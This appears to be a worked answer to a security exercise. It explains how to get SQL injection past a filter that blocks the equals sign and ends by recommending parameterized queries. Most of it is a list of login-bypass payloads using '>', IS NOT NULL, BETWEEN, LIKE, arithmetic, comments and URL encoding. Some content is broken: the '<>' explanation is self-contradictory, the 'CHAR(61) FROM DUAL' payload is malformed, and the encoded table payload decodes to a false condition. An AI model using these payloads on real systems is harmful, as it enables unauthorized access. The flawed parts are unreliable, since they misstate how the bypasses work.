# Question B.4 — Defeating a Filter on the Equals Sign

A filter that blocks the equals sign (`=`) is still a **blacklist defence** and can be defeated using SQL constructs that achieve the same logical effect without the `=` character.

## 1. Comparison operators other than `=`

The attacker can substitute greater-than or greater-than-or-equal operators, which are always true in common payloads:

```
' OR 1 > 0--
' OR 1 >= 1--
' OR 2 > 1--
```

For example, `' OR 1 > 0--` transforms the query:

```sql
SELECT * FROM users WHERE username = 'alice' AND password = '' OR 1 > 0--'
```

Since `1 > 0` is `TRUE`, the `WHERE` clause is always satisfied, producing the same authentication bypass.

## 2. IS NULL / IS NOT NULL

The attacker can use the `IS NULL` or `IS NOT NULL` predicates, which do not require `=`:

```
' OR username IS NOT NULL--
' OR password IS NOT NULL--
' OR username IS NULL--
```

`' OR username IS NOT NULL--` returns all users whose name is not `NULL` — typically every row in the table.

## 3. Arithmetic / logical expressions (truthiness)

Many databases coerce non-zero integers to `TRUE` in a boolean context:

```
' OR 1+1--      -- evaluates to 2, which is truthy
' OR 2/2--      -- evaluates to 1, which is truthy
' AND 1--       -- if the context evaluates the expression as truthy
```

## 4. String functions

The attacker can use built-in functions to produce a true condition:

```
' OR LENGTH('test') > 0--
' OR ASCII('a') > ASCII('A')--
```

These use function calls and `>` to achieve a tautology without ever using `=`.

## 5. LIKE and other string operators

```
' OR username LIKE 'a%'--
```

This returns all users whose names start with `a`. If the attacker knows a valid username prefix, this can be used to log in as that user.

## 6. BETWEEN operator

`BETWEEN` does not require `=`:

```
' OR username BETWEEN 'a' AND 'z'--
' OR 1 BETWEEN 0 AND 2--
```

Both are always-true conditions.

## 7. SQL comment to neutralize the query

The simplest bypass: a quote followed by a comment marker:

```
' --
```

This closes the string literal and comments out the remainder of the query. While this alone does not bypass authentication, it demonstrates that the filter has not addressed the fundamental problem of input not being separated from code.

## 8. The `<>` ("not equal") operator

Some database contexts can exploit the `<>` operator (standard SQL for "not equal"):

```
' OR 1 <> 0--
```

If the filter does a simple substring check for `=`, the `<>` operator passes through because `=` is embedded within the `<>` token. In many implementations, a naive `if '=' in input` check would indeed trigger on `<>`, but a proper token-level analysis would not. Either way, alternative approaches above guarantee bypass.

## 9. Hex / encoded form of `=`

If the filter checks the raw input, the attacker can send `=` in an encoded form that the filter misses but the database interprets correctly. For instance, sending `%3D` (URL-encoded `=`) would bypass a naive string-search filter that runs before URL decoding. Similarly, in databases that support hex literals:

```
' OR CHAR(61) FROM DUAL--   -- CHAR(61) is ASCII for '=', used in string construction
```

## Summary

The filter on `=` is defeated because **SQL has many equivalent constructs** for expressing the same logical condition. The most direct bypasses are:

| Technique | Payload | Effect |
|---|---|---|
| Greater-than | `' OR 1 > 0--` | Always true |
| IS NOT NULL | `' OR username IS NOT NULL--` | Returns all rows |
| Arithmetic | `' OR 1+1--` | Truthy expression |
| String functions | `' OR LENGTH('x') > 0--` | Always true |
| BETWEEN | `' OR 1 BETWEEN 0 AND 2--` | Always true |
| URL encoding | `%27%20OR%201%3D%200--` | Encoded `=` bypasses pre-decode filter |
| Not-equal | `' OR 1 <> 0--` | Uses `<>` not `=` |

Again, **blacklist filtering is inherently unreliable**. The only secure defence is **parameterized queries** (prepared statements), which ensure that user input is always treated as data and never interpreted as SQL code.
